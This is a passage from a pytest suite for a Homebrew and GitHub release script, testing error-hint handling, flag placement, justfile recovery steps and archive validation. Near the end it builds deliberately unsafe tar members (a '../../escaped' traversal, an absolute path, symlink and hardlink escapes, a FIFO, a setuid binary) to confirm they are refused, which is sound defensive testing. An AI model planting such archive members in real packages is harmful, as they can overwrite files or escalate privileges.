            # (`type(error)(...)`, an aliased partial, an IfExp, a re-run
            # `__init__`) it flags an error nobody audits (adversary F1,
            # fourteenth review).
            if any(k.arg == "self_sufficient" for k in node.keywords) and not (
                isinstance(node.func, ast.Name) and node.func.id in watched
            ):
                lines.append(node.lineno)
    # The flag is read at catch time by the guards, so setting it after
    # construction is a false flag the constructor audit never sees (X1).
    # Syntax-matching the forms of a write (`x.f = ...`, a tuple target, a
    # `for` target, `setattr`, `__dict__`, `vars()`, a method on the class)
    # lost to a new form in each of two rounds, so the rule is closed instead:
    # ReleaseError holds a docstring and `__init__` and nothing else, only
    # `__init__` may mention the flag by name, and no reflective write exists.
    # The runtime fixture re-audits every instance built under test as well.
    init_body = set()
    for cls in ast.walk(tree):
        if isinstance(cls, ast.ClassDef) and cls.name == "ReleaseError":
            for member in cls.body:
                is_doc = isinstance(member, ast.Expr) and isinstance(
                    member.value, ast.Constant
                )
                if isinstance(member, ast.FunctionDef) and member.name == "__init__":
                    init_body.update(id(inner) for inner in ast.walk(member))
                elif not is_doc:
                    lines.append(member.lineno)  # a method, classmethod, attribute
    reflective = {"setattr", "vars", "__setattr__", "__dict__"}
    for node in ast.walk(tree):
        if id(node) in init_body:
            continue
        stores_flag = (
            isinstance(node, ast.Attribute)
            and node.attr == "self_sufficient"
            and not isinstance(node.ctx, ast.Load)
        )
        reflective_use = (
            isinstance(node, ast.Attribute) and node.attr in reflective
        ) or (isinstance(node, ast.Name) and node.id in reflective)
        names_flag = isinstance(node, ast.Constant) and node.value == "self_sufficient"
        if stores_flag or reflective_use or names_flag:
            lines.append(node.lineno)
    return sorted(set(lines))


def test_self_sufficient_is_declared_exactly_where_a_hint_is_carried(release):
    """The flag and the hint have to agree in BOTH directions.

    A hint-carrying raise site that forgets `self_sufficient=True` gets a
    second, conflicting hint appended -- the doubled-"already published"
    defect that shipped in 0c19acb and 2efe431. A site flagged WITHOUT a hint
    is the opposite and worse failure: both wraps pass it through untouched, so
    the operator gets no route at all. Five such false flags, including one on
    `fetch_bottle`'s `source.sha256` integrity check, passed all 143 tests when
    only the first direction was checked (adversary G1, tenth review,
    2026-10-23).

    The set of hint names is read off the module, not listed here, and the
    message is scanned in positional AND keyword arguments (A10). A message
    held in a local variable is refused outright (A9): `msg = f"...{HINT}";
    raise ReleaseError(msg)` hides the hint from any syntactic check, and the
    one legitimate bare name is `_require`'s own pass-through of `message`.
    """
    hint_names = {name for name in dir(release) if name.endswith("_HINT")}
    assert len(hint_names) >= 4, hint_names
    # `main` composes through a local named `hint`, chosen between two
    # constants, so the local counts as carrying one.
    carriers = hint_names | {"hint"}

    def carries(expressions):
        return any(
            isinstance(inner, ast.Name) and inner.id in carriers
            for expression in expressions
            for inner in ast.walk(expression)
        )

    disagree, hidden, flagged, unseen = [], [], 0, []
    for (
        line,
        expressions,
        declares,
        in_require,
        called_require,
        odd,
    ) in _release_error_calls(release):
        if in_require:
            continue
        unseen += [(line, kind) for kind in odd]
        flagged += declares
        if carries(expressions) != declares:
            disagree.append(
                (line, "carries a hint" if carries(expressions) else "no hint")
            )
        # The message argument itself may not be an opaque local. For
        # `_require(condition, message)` that is the second positional; for
        # `ReleaseError(message)` the first.
        message = expressions[1] if called_require else expressions[0]
        if isinstance(message, ast.Name) and message.id not in carriers:
            hidden.append(line)
    assert unseen == [], f"forms this check cannot read, at release.py lines: {unseen}"
    assert _release_error_aliases() == [], "ReleaseError/_require subclassed or aliased"
    assert disagree == [], f"flag and hint disagree at release.py lines: {disagree}"
    assert hidden == [], f"message hidden in a local at release.py lines: {hidden}"
    assert flagged == SELF_SUFFICIENT_SITES, flagged


@pytest.mark.parametrize(
    ("hint_name", "already_published_count"),
    [("BOTTLE_FALLBACK_HINT", 1), ("HEAD_KEG_HINT", 0)],
    ids=["bottle_fallback", "head_keg"],
)
def test_a_failure_that_already_names_its_remedy_is_not_given_a_second_one(
    monkeypatch, release, cut, hint_name, already_published_count
):
    """Every self-sufficient hint already says how far the release got and
    names the one route out of its own failure. Appending the
    generic hint on top states the claim twice, joined by "..", with two
    conflicting recipes: `brew reinstall --build-from-source` from the bottle
    hint against the justfile's "pour the bottle", which is the step that just
    failed (adversary F1, 2026-10-23).

    The expected count is per-hint rather than a flat 1: BOTTLE_FALLBACK_HINT
    uses the phrase "already published" once, HEAD_KEG_HINT not at all (it says
    "The bottle this release published is fine"). Both numbers go UP by one the
    moment the guard stops covering that hint, so each case fails on the bug
    while asserting the true text of its own hint.
    """
    hint = getattr(release, hint_name)
    if hint_name == "HEAD_KEG_HINT":
        hint = hint.format(keg="sudo-secretspec/HEAD-7c1f700")
    _published(monkeypatch, release)

    def boom(**_kwargs):
        raise release.ReleaseError(
            f"no usable macOS bottle for the tag\n{hint}", self_sufficient=True
        )

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert message.count("already published") == already_published_count, message
    # Neither generic hint was appended, and the error's own remedy survived
    # whole -- the point of passing it through rather than re-dressing it.
    assert release.RESUME_BY_HAND_HINT not in message
    assert release.RESUME_TAG_ONLY_HINT not in message
    assert hint in message
    assert ".." not in message


@pytest.mark.parametrize("gh_fails", [False, True], ids=["created", "gh_failed"])
def test_release_created_is_set_only_once_gh_release_create_returns(
    monkeypatch, release, cut, gh_fails
):
    """The flag the resume wording depends on, pinned where it is actually
    assigned.

    Every other test in this file stubs `create_tag_and_release` and sets both
    flags by hand, so flipping the real `state.release_created = True` to
    `False` left all 133 tests green (mutation M22, 2026-10-23) -- the same
    shape as the M9 miss: a guard whose only test never reaches the code that
    sets it. This test runs the real function.
    """
    state = release.CleanupState()
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: "")

    def fake_run(argv, **kwargs):
        if gh_fails and argv[:3] == ["gh", "release", "create"]:
            raise subprocess.CalledProcessError(1, argv, stderr="release exists\n")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)

    if gh_fails:
        with pytest.raises(subprocess.CalledProcessError):
            release.create_tag_and_release(cut, "notes", state, dry_run=False)
        # The tag is out there, but there is no Release to finish from.
        assert state.tag_pushed is True
        assert state.release_created is False
    else:
        release.create_tag_and_release(cut, "notes", state, dry_run=False)
        assert state.tag_pushed is True
        assert state.release_created is True


def test_release_created_survives_a_notes_file_that_cannot_be_closed(
    monkeypatch, release, cut
):
    """The flag is set INSIDE the `with`, right after the call that earns it.

    Outside it, an OSError out of `__exit__` -- an EIO or ENOSPC from the final
    `close()`, or an `unlink` failing with anything other than
    FileNotFoundError -- leaves the flag False after a fully successful
    `gh release create`, and the operator is then sent looking for a Release
    that exists. Restoring the pre-2efe431 placement left all 138 tests green
    (mutation NA, adversary F3, ninth review, 2026-10-23): the one test that
    runs the real function never made the block's exit fail, and every other
    test stubs the function and sets the flag by hand.
    """

    class ExplodingNotes:
        """A NamedTemporaryFile whose exit fails after a clean body."""

        def __init__(self, *_args, **_kwargs):
            self.name = "/tmp/notes-that-cannot-be-closed.md"

        def __enter__(self):
            return self

        def __exit__(self, *_exc):
            raise OSError(5, "I/O error")

        def write(self, _text):
            return None

        def flush(self):
            return None

    state = release.CleanupState()
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: "")
    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    monkeypatch.setattr(
        release, "tempfile", types.SimpleNamespace(NamedTemporaryFile=ExplodingNotes)
    )

    with pytest.raises(OSError):
        release.create_tag_and_release(cut, "notes", state, dry_run=False)
    assert state.tag_pushed is True
    assert state.release_created is True


def test_a_post_publication_command_failure_keeps_the_command_output(
    monkeypatch, release, cut
):
    """`main`'s handler intercepts the CalledProcessError, so __main__'s own
    `except subprocess.CalledProcessError: raise SystemExit(describe(error))`
    can no longer fire for anything inside `_release_body`. Without the
    `describe` branch the operator loses the failed command's stderr -- the
    entire reason brew refused -- which is exactly what `describe` exists to
    prevent (adversary F3.1, 2026-10-23).
    """
    _published(monkeypatch, release)

    def boom(**_kwargs):
        raise subprocess.CalledProcessError(
            1,
            ["brew", "install", "sudo-secretspec"],
            stderr="Error: The `brew link` step did not complete successfully\n",
        )

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert "brew link" in message, message
    assert release.RESUME_BY_HAND_HINT in message


def test_a_post_publication_failure_before_the_release_exists_says_so(
    monkeypatch, release, cut
):
    """`tag_pushed` is set between `git push` of the tag and `gh release
    create`, so a failure in between left the operator told "the tag AND
    Release are already published" when only the tag was -- and the
    justfile's hand-finish needs a Release that does not exist (adversary F4,
    2026-10-23).
    """
    _published(monkeypatch, release, release_created=False)

    def boom(**_kwargs):
        raise RuntimeError("gh release create failed")

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert release.RESUME_TAG_ONLY_HINT in message, message
    assert release.RESUME_BY_HAND_HINT not in message
    assert "and Release are already published" not in message


def test_a_post_publication_interrupt_is_not_redressed_as_a_release_error(
    monkeypatch, release, cut
):
    """The handler catches `Exception`, not `BaseException`, so a
    `BaseException` from a non-signal source passes through as itself. Widening
    it is the natural wrong answer to "is there a post-publication path with no
    hint?", and nothing else in the suite would notice (mutation M18).

    Note what this does NOT describe. A real post-publication Ctrl-C does not
    raise `KeyboardInterrupt` at all: `interrupt_cleanup` replaces the SIGINT
    and SIGTERM handlers for the whole of `_release_body` with one that raises
    `ReleaseError("interrupted by SIGINT")`, and with a Python signal handler
    installed CPython never raises `KeyboardInterrupt`. That error is an
    `Exception`, so it is redressed and given the hint -- correctly, since the
    tag is out. Nothing inside `_release_body` raises `SystemExit` either. An
    earlier version of this docstring offered both as the scenario (adversary
    F4, 2026-10-23).
    """
    _published(monkeypatch, release)

    def boom(**_kwargs):
        raise KeyboardInterrupt

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(KeyboardInterrupt):
        release.main(["--version", cut.version, "--skip-tests"])


@pytest.mark.parametrize(
    "kind", ["os_error", "unflagged_release_error"], ids=["os_error", "release_error"]
)
def test_an_error_that_merely_quotes_a_hint_still_gets_the_resume_path(
    monkeypatch, release, cut, kind
):
    """The guard reads `error.self_sufficient`, never the message, and both
    halves of `isinstance(error, ReleaseError) and error.self_sufficient` are
    load-bearing.

    An error whose text merely QUOTES a hint -- `gh` or `brew` stderr that
    echoed one back, a `_require` reporting a rejected field by printing its
    value -- must still get the resume path. Detecting self-sufficiency by
    substring is what made that fail: the fragment matched and the error was
    passed through with NO hint at all, which is the mirror image of the
    doubled hint and strictly worse, silence instead of noise. Dropping the
    `isinstance` half left all 135 tests green (mutation N4, adversary F3.1,
    2026-10-23); reading the message instead of the flag is what shipped in
    2efe431 (adversary F1, ninth review).
    """
    _published(monkeypatch, release)
    quoted = release.RESUME_BY_HAND_HINT

    def boom(**_kwargs):
        if kind == "os_error":
            raise OSError(f"brew said: {quoted}")
        # A ReleaseError that quotes a hint without declaring itself
        # self-sufficient: the flag says it is not, so the hint is appended.
        raise release.ReleaseError(f"tap formula mentions: {quoted}")

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert release.RESUME_BY_HAND_HINT in message, message
    if kind == "os_error":
        assert "OSError" in message


def test_a_release_error_without_a_hint_is_not_prefixed_with_its_type(
    monkeypatch, release, cut
):
    """The three-way `detail` branch names the type for anything nobody
    enumerated, and deliberately does NOT for a ReleaseError, whose message is
    curated operator-facing prose. That arm was pinned by nothing: both
    `detail = f"{type(error).__name__}: {error}"` and `message = repr(error)`
    left all 135 tests green (mutations N7 and N9, adversary F3.2,
    2026-10-23), the second rendering the message as
    `ReleaseError('tap working tree is dirty: ...'). The tag and ...`.
    """
    _published(monkeypatch, release)

    def boom(**_kwargs):
        raise release.ReleaseError("tap working tree is dirty: /tmp/tap")

    monkeypatch.setattr(release, "brew_install_and_test", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.main(["--version", cut.version, "--skip-tests"])
    message = str(caught.value)
    assert message.startswith("tap working tree is dirty: /tmp/tap"), message
    assert "ReleaseError" not in message


@pytest.mark.parametrize(
    ("kind", "keeps_its_own_route"),
    [("flagged", True), ("quoting", False), ("os_error", False)],
    ids=["flagged", "merely_quoting", "os_error_quoting"],
)
def test_a_bottle_failure_does_not_double_a_hint_the_inner_error_already_carried(
    monkeypatch, release, cut, tmp_path, kind, keeps_its_own_route
):
    """`fetch_bottle` composes its own hint onto whatever it caught, and the
    error it can catch with a hint already on it is reachable: the
    `source.sha256` comparison is the run's FIRST archive download, so
    `archive_facts` exhausting its attempts raises a ReleaseError ending in
    RESUME_BY_HAND_HINT.

    `main`'s guard structurally cannot fix this -- the composition happens
    before it sees anything, so it correctly re-raises untouched -- which is
    why the guard has to be at the inner wrap too (adversary F1, 2026-10-23).
    Here the appended bottle route is the MORE wrong of the two, because what
    failed was a source download.

    The three cases pin that the guard reads the FLAG and not the message, at
    this site as well as at `main`'s: an error that merely quotes a hint, and a
    non-ReleaseError that quotes one, both still need the bottle route. A
    substring test here stripped it from any `bottle_entry` validation failure
    whose echoed field value contained the sentence (adversary F1 and F2, ninth
    review, 2026-10-23).
    """
    detail = "could not fetch the archive after 5 attempts: connection reset. "
    if kind == "os_error":
        inner = OSError(detail + release.RESUME_BY_HAND_HINT)
    else:
        inner = release.ReleaseError(
            detail + release.RESUME_BY_HAND_HINT,
            self_sufficient=kind == "flagged",
        )

    def boom(*_a, **_k):
        raise inner

    # Injected at the first call inside the try rather than at
    # `archive_sha256`, because reaching that line needs the whole artifact
    # pipeline to succeed first -- the earlier version of this test raised a
    # FileNotFoundError on the missing source.sha256 instead and so proved
    # nothing about the guard. The guard covers the whole `except`, and the
    # reachable producer of a hint-carrying inner error is documented at the
    # guard itself.
    monkeypatch.setattr(release, "output", lambda argv, **kwargs: "deadbeef")
    monkeypatch.setattr(release, "find_run", boom)

    with pytest.raises(release.ReleaseError) as caught:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    message = str(caught.value)
    if keeps_its_own_route:
        assert message.count("already published") == 1, message
        assert release.BOTTLE_FALLBACK_HINT not in message
    else:
        # Not self-sufficient, so the bottle route is appended exactly once.
        assert release.BOTTLE_FALLBACK_HINT in message, message
        assert "no usable macOS bottle" in message


def test_the_real_archive_download_failing_is_not_given_the_bottle_route(
    monkeypatch, release, cut, tmp_path
):
    """The producer the docstring above names, run for real.

    Every other test of `fetch_bottle`'s guard injects a pre-flagged error at
    `find_run`, a stub standing in for the raise site -- the fifth time the
    unpinned thing was the line a stub replaces. Here only the network is
    replaced: the real `archive_sha256` reaches the real `archive_facts`, which
    exhausts its retries and raises the real hint-carrying ReleaseError, and
    `fetch_bottle` has to pass it through. Moving that hint into a local, or
    dropping `self_sufficient=True` at the raise site, restores the doubled
    "already published" with two conflicting routes -- a syntactic check on
    the AST test could not tell (adversary G2, A9, tenth review, 2026-10-23).
    """
    real_archive_sha256 = release.archive_sha256
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
    )
    monkeypatch.setattr(release, "archive_sha256", real_archive_sha256)

    def reset(*_args, **_kwargs):
        raise urllib.error.URLError("connection reset")

    monkeypatch.setattr(release._OPENER, "open", reset)
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)

    with pytest.raises(release.ReleaseError) as caught:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    message = str(caught.value)
    assert "could not fetch" in message, message
    assert message.count("already published") == 1, message
    assert release.BOTTLE_FALLBACK_HINT not in message
    assert "no usable macOS bottle" not in message


def _hint_tail(hint):
    """The literal text a hint ends with: after the last `{placeholder}` of one
    that is used with `.format`, else the whole of it."""
    return hint.rsplit("}", 1)[-1] if "}" in hint else hint


def _audit_error(hints, message, flagged):
    """True when the flag agrees with the message: a self-sufficient error ENDS
    in one of the hints (they are always appended last), and one that does not
    is not flagged. An error that merely QUOTES a hint mid-message, as
    `bottle_entry` does when it echoes a rejected field, is not a carrier."""
    ends = any(message.endswith(_hint_tail(hint)) for hint in hints)
    return flagged == ends


def test_the_error_audit_rejects_both_disagreements_and_accepts_a_quote():
    hints = ["do not re-run -- finish by hand.", "build locally {keg} (see caveats)."]
    assert _audit_error(hints, "boom. do not re-run -- finish by hand.", True)
    assert _audit_error(hints, "boom. build locally X (see caveats).", True)
    assert _audit_error(hints, "boom", False)
    # A false flag: silence, no route.
    assert not _audit_error(hints, "boom", True)
    # A hint with no flag: a second, conflicting hint is appended later.
    assert not _audit_error(hints, "boom. do not re-run -- finish by hand.", False)
    # The hint quoted inside a rejected value is not a hint carried.
    assert _audit_error(
        hints, "bad path 'do not re-run -- finish by hand.' here", False
    )


@pytest.fixture(autouse=True)
def _every_release_error_built_by_release_py_agrees_with_its_hint(release):
    """Behavioural twin of the AST test. Syntax can be dodged (a hint built in a
    helper, an alias constant, a subclass, a computed flag: sixteen such edits
    passed 145 tests in the eleventh review, 2026-10-23); this asks what each
    error release.py actually constructs while a test runs says and declares."""
    module = release
    hints = [getattr(module, name) for name in dir(module) if name.endswith("_HINT")]
    real_init = module.ReleaseError.__init__
    problems = []
    built = []

    def checked(self, *args, **kwargs):
        real_init(self, *args, **kwargs)
        caller = sys._getframe(1).f_code.co_filename
        if caller == str(RELEASE_PY) and args:
            built.append((self, str(args[0])))
            if not _audit_error(hints, str(args[0]), self.self_sufficient):
                problems.append((str(args[0])[-80:], self.self_sufficient))

    module.ReleaseError.__init__ = checked
    yield
    # The guards read the flag when they CATCH the error, not when it is built,
    # so audit every instance again with the flag it has now: this sees a write
    # in any syntax (adversary X1 and V1-W5, twelfth and thirteenth reviews).
    # Both halves are read now: the message too, since `error.args = ...` can
    # drop the hint after construction.
    for error, message in built:
        current = str(error)  # what __main__ prints: SystemExit(str(error))
        if not _audit_error(hints, current, error.self_sufficient):
            problems.append((current[-80:], error.self_sufficient))
    assert problems == [], f"flag and message disagree: {problems}"


def test_the_tag_only_hint_and_the_justfile_rule_it_points_at_stay_together(release):
    """`RESUME_TAG_ONLY_HINT` sends the operator to a rule in the justfile, and
    that rule is keyed on a sentence release.py prints. If either drifts the
    operator is pointed at a rule that no longer exists, or follows the
    post-publication one, whose `brew reinstall` pours the PREVIOUS release's
    bottle in this state. Reverting the hint to its 2efe431 wording, and
    deleting the justfile bullet, both passed 143 tests (adversary G4, A16 and
    A17, tenth review, 2026-10-23).
    """
    hint = release.RESUME_TAG_ONLY_HINT
    assert "gh release view" in hint
    assert f"--repo {release.FORK_REPO}" in hint
    assert "do not re-run `just release`" in hint
    # The rule it names, not the post-publication one that pours the previous
    # bottle (adversary J3, eleventh review, 2026-10-23).
    assert "'no formula commit yet' rule" in hint
    # Not the post-publication wording, which claims the Release exists.
    assert "Release are already published" not in hint
    justfile = (ROOT / "justfile").read_text(encoding="utf-8")
    sentence = (
        "The tag is pushed, but release.py did not see `gh release create` succeed"
    )
    assert sentence in hint
    # The justfile wraps its comment lines, so compare with the comment
    # markers and line breaks removed -- and only inside THIS bullet, which
    # ends at the next `# - ` line of the raw file, so a phrase cannot migrate
    # to a neighbouring bullet and still satisfy the pin (adversary F4b and K8).
    raw = justfile.splitlines()
    starts = [i for i, line in enumerate(raw) if line.startswith("# - ")]
    bounds = [
        *starts[1:],
        next(
            i
            for i, line in enumerate(raw)
            if not line.startswith("#") and i > starts[0]
        ),
    ]
    bullets = [
        " ".join(line.removeprefix("#").strip() for line in raw[a:b])
        for a, b in zip(starts, bounds, strict=False)
    ]
    holding = [b for b in bullets if sentence in b]
    assert len(holding) == 1, len(holding)
    bullet = holding[0]
    assert "no formula commit yet" in bullet
    # Steps in order; the operator reads them top to bottom.
    marks = [bullet.index(f" {n}. ") for n in range(1, 6)]
    assert marks == sorted(marks), marks
    end = len(bullet)
    step1, step2, step3, step4, step5 = (
        bullet[marks[i] : marks[i + 1] if i < 4 else end] for i in range(5)
    )
    fork = release.FORK_REPO
    # Step 1 is the command the hint promises the rule starts with.
    assert f"`gh release view <tag> --repo {fork}`" in step1
    # Every command the operator copies names the fork explicitly. Only the
    # bare mention of the command the sentence quotes is exempt, by exact text:
    # no word-count or prefix exemption (K3, K4, K13).
    # Pair the backticks first and look inside every span, so a command that
    # does not START with `gh ` (an env prefix, `git fetch && gh ...`) is seen
    # (adversary B1, B2, fourteenth review).
    # A run of backticks is ONE delimiter (a ``double`` span is markdown
    # too), and each shell segment of a span is a command of its own.
    gh = re.compile(r"\bgh\b", re.IGNORECASE)
    pieces = re.split(r"`+", bullet)
    spans, prose = pieces[1::2], " ".join(pieces[0::2])
    bare = "gh release create"
    # The exemption is the whole span, as before: never a segment of one.
    checked = [span for span in spans if gh.search(span) and span != bare]
    for span in checked:
        assert "{owner}" not in span and "cachix" not in span, span
    segments = [
        segment.strip()
        for span in checked
        for segment in re.split(r"&&|\|\||[;|]|\$\(", span)
    ]
    commands = [s for s in segments if gh.search(s)]
    assert len(commands) >= 4, commands
    # One gh per checked command, and none in the prose but step 4's name.
    assert all(len(gh.findall(c)) == 1 for c in commands), commands
    assert len(gh.findall(prose)) == prose.count("(gh attestation verify "), prose
    for command in commands:
        assert command.startswith("gh "), command
        assert f"--repo {fork}" in command, command
        if command.startswith("gh release create"):
            assert "--draft" in command, command
            assert "--verify-tag" in command, command
        assert not command.startswith(("gh release upload", "gh api")), command
    # The title is read and checked in ONE chain with the create, so an empty
    # title stops it (an `|| echo` guard returns 0 and the create still runs:
    # adversary F4, thirteenth review).
    chain = (
        "title=$(git tag -l --format='%(contents:subject)' <tag>) && test -n "
        '"$title" && gh release create <tag> --draft --verify-tag --repo '
        f'{fork} --title "$title" --notes-file <notes>'
    )
    # The whole span, not a substring of it: a fallback appended inside the
    # same backticks would run exactly when the guard fires (adversary B3).
    assert f"`{chain}`" in step2, step2
    assert "|| echo" not in step2
    # Nothing tells the operator to upload assets by hand.
    assert "Never upload assets by hand" in step3
    assert "gh release upload" not in bullet
    assert f"`gh release edit <tag> --repo {fork} --draft=false`" in step4, step4
    # Step 4 names the checks the hand route has to reproduce, in order, and
    # the one-download condition they depend on.
    names = [
        "fetch_linux",
        "wait_for_deb_publish",
        "fetch_bottle",
        "gh release edit <tag>",
        "update_formula_commit",
        "require_archive_matches_tag",
        "sync_tap",
        "merge_bottle",
        "verify_release_assets",
    ]
    at = [step4.index(name) for name in names]
    assert at == sorted(at), dict(zip(names, at))
    assert "In `_release_body` order" in step4
    assert "ONE download" in step4
    assert "gh attestation verify" in step4
    # `verify_readback` requires the NEW engine installed, so it comes after the
    # install in step 5, never in step 4 (adversary F3).
    assert "verify_readback" in step5 and "verify_readback" not in step4


def test_a_bottle_json_quoting_a_hint_still_gets_the_bottle_route(
    monkeypatch, release, cut, tmp_path
):
    """The reachable false positive the substring guard had, end to end.

    `bottle_entry` reports every bottle-JSON validation failure by echoing the
    rejected value, so a `formula.path` carrying the sentence "finish by hand
    per the justfile RESUME RULES" produced a ReleaseError whose text matched
    the registry -- and `fetch_bottle` re-raised it with no
    BOTTLE_FALLBACK_HINT and without the "no usable macOS bottle" framing. The
    bottle job's filesystem stays writable between build and attest (see
    `fetch_bottle`), so the JSON's content is attacker-reachable and could
    choose which recovery route the operator was shown (adversary F1, ninth
    review, 2026-10-23).

    This test fails on the substring guard and passes on the flag.
    """
    quoted = f"Library/Taps/x/y/Formula/z.rb -- {release.RESUME_BY_HAND_HINT}"
    fake_bottle_run(
        monkeypatch,
        release,
        cut,
        runs=[{"databaseId": 8, "headSha": TAG_SHA}],
        doc=bottle_json(release, cut, path=quoted),
    )
    with pytest.raises(release.ReleaseError) as caught:
        release.fetch_bottle(cut, tmp_path, dry_run=False)
    message = str(caught.value)
    assert "formula path" in message, message
    assert release.BOTTLE_FALLBACK_HINT in message, message
    assert "no usable macOS bottle" in message


def test_an_unfingerprintable_tree_logs_what_actually_went_wrong(
    release, tmp_path, capsys
):
    """The caller's `_require` can only offer three causes at once -- "not a
    single prefixed directory, or a refused member, or could not be
    fingerprinted" -- attack first and accident last, for what is usually
    neither: v0.19.1-sudo.15 ran out of disk after publishing.

    Nothing held this log line in place (mutation M14 deleted it and all 126
    tests still passed), and the type is the point: `OSError` reads very
    differently from `SpecialFileError` (adversary F2 and F3.3, 2026-10-23).
    """
    missing = tmp_path / "not-there.tar.gz"
    assert release.extracted_tree(missing, prefix="root") is None
    out = capsys.readouterr().out
    assert "cannot fingerprint" in out, out
    assert "FileNotFoundError" in out, out


def test_a_special_file_member_is_refused_so_the_filter_choice_is_pinned(
    release, tmp_path
):
    """`filter="data"` and `filter="tar"` both refuse `..`, so the traversal
    test cannot tell them apart -- swapping `data` for `tar` was an undetected
    one-token mutation (adversary F4, 2026-10-23).

    A special file is the difference the docstring and the operator-facing
    message both claim: `tar` extracts a FIFO happily, and since
    `tree_entries` records neither FIFOs nor directories it would be invisible
    in the fingerprint. `data` raises SpecialFileError.
    """
    evil = tmp_path / "fifo.tar.gz"
    with tarfile.open(evil, "w:gz") as tf:
        member = tarfile.TarInfo("root/pipe")
        member.type = tarfile.FIFOTYPE
        tf.addfile(member)
        body = b"ordinary\n"
        plain = tarfile.TarInfo("root/plain.txt")
        plain.size = len(body)
        tf.addfile(plain, io.BytesIO(body))

    assert release.extracted_tree(evil, prefix="root") is None


@pytest.mark.parametrize("flags", [[], ["--build-from-source"]])
def test_main_pours_the_bottle_unless_told_to_build_from_source(
    monkeypatch, release, cut, flags
):
    seen = []
    monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    monkeypatch.setattr(
        release, "fetch_bottle", lambda *a, **k: seen.append("fetch") or []
    )
    monkeypatch.setattr(
        release, "publish_release", lambda *a, **k: seen.append("publish")
    )
    monkeypatch.setattr(release, "merge_bottle", lambda *a, **k: seen.append("merge"))
    monkeypatch.setattr(release, "sync_tap", lambda *a, **k: seen.append("sync"))
    monkeypatch.setattr(
        release,
        "brew_install_and_test",
        lambda **k: seen.append(f"install source={k['build_from_source']}") or "p",
    )
    release.main(["--version", cut.version, "--dry-run", "--skip-tests", *flags])
    if flags:
        assert seen == ["publish", "sync", "install source=True"]
    else:
        # The bottle is awaited before finalizing the draft release and before
        # the tap moves, then merged after the tap sync.
        assert seen == ["fetch", "publish", "sync", "merge", "install source=False"]


# Linux release media is deliberately much narrower than a source archive.
def linux_media(release, cut, dest, *, extra=None, omit=None):
    name = release.linux_asset_name(cut)
    path = dest / name
    prefix = name.removesuffix(".tar.gz")
    with tarfile.open(path, "w:gz") as archive:
        for relative in sorted(release.linux_media_files(cut) - {omit}):
            member = tarfile.TarInfo(f"{prefix}/{relative}")
            member.mode = (
                0o755 if relative in release.LINUX_MEDIA_EXECUTABLES else 0o644
            )
            body = b"installer payload\n"
            member.size = len(body)
            archive.addfile(member, io.BytesIO(body))
        if extra:
            archive.addfile(extra, io.BytesIO(b""))
    checksum = dest / f"{name}.sha256"
    checksum.write_text(f"{release.file_sha256(path)}  {name}\n")
    return path, checksum


def test_linux_media_accepts_the_installable_layout(release, cut, tmp_path):
    tarball, _ = linux_media(release, cut, tmp_path)
    release.validate_linux_media(cut, tarball)


@pytest.mark.parametrize(
    "kind",
    [
        "traversal",
        "absolute",
        "symlink",
        "hardlink",
        "fifo",
        "extra",
        "duplicate",
        "setuid",
    ],
)
def test_linux_media_rejects_unsafe_members_before_extraction(
    release, cut, tmp_path, kind, monkeypatch
):
    prefix = release.linux_asset_name(cut).removesuffix(".tar.gz")
    member = tarfile.TarInfo(f"{prefix}/extra")
    member.mode = 0o644
    if kind == "traversal":
        member.name = "../../escaped"
    elif kind == "absolute":
        member.name = "/escaped"
    elif kind == "symlink":
        member.type = tarfile.SYMTYPE
        member.linkname = "../../escaped"
    elif kind == "hardlink":
        member.type = tarfile.LNKTYPE
        member.linkname = f"{prefix}/LICENSE"
    elif kind == "fifo":
        member.type = tarfile.FIFOTYPE
    elif kind == "duplicate":
        member.name = f"{prefix}/LICENSE"
    elif kind == "setuid":
        member.name = f"{prefix}/libexec/sudo-secretspec"
        member.mode = 0o4755
    tarball, _ = linux_media(
        release,
        cut,
        tmp_path,
        extra=member,
        omit="libexec/sudo-secretspec" if kind == "setuid" else None,
    )
    # No extraction may happen at all for a rejected member.
    monkeypatch.setattr(
        release,
        "extracted_tree",
        lambda *a, **k: pytest.fail("unsafe archive extracted"),
    )
    with pytest.raises(release.ReleaseError, match="Linux media member"):
        release.validate_linux_media(cut, tarball)
    assert not (tmp_path / "escaped").exists()


def test_linux_media_requires_every_installer_file(release, cut, tmp_path):
    tarball, _ = linux_media(
        release, cut, tmp_path, omit="share/sudo-secretspec/AI-GUIDANCE.md"
    )
    with pytest.raises(release.ReleaseError, match="missing required"):
        release.validate_linux_media(cut, tarball)


def fake_linux_run(
    monkeypatch,
    release,
    cut,
    dest,
    *,
    published=None,
    corrupt_published=False,
    fail_attestation=False,
    view=None,
):
    tarball, checksum = linux_media(release, cut, dest)
    names = [tarball.name, checksum.name]
    attestations = []
    calls = []

    def output(argv, **kwargs):
        if argv[:2] == ["git", "rev-parse"]:
            return "a" * 40
        if argv[:3] == ["gh", "run", "view"]:
            return view or run_view_json()
        assert argv[:3] == ["gh", "release", "view"]
        return json.dumps(
            {
                "assets": [
                    {"name": name}
                    for name in (names if published is None else published)
                ]
            }
        )

    def run(argv, **kwargs):
        calls.append(argv)
        if argv[:3] == ["gh", "release", "download"]:
            name = argv[argv.index("--pattern") + 1]
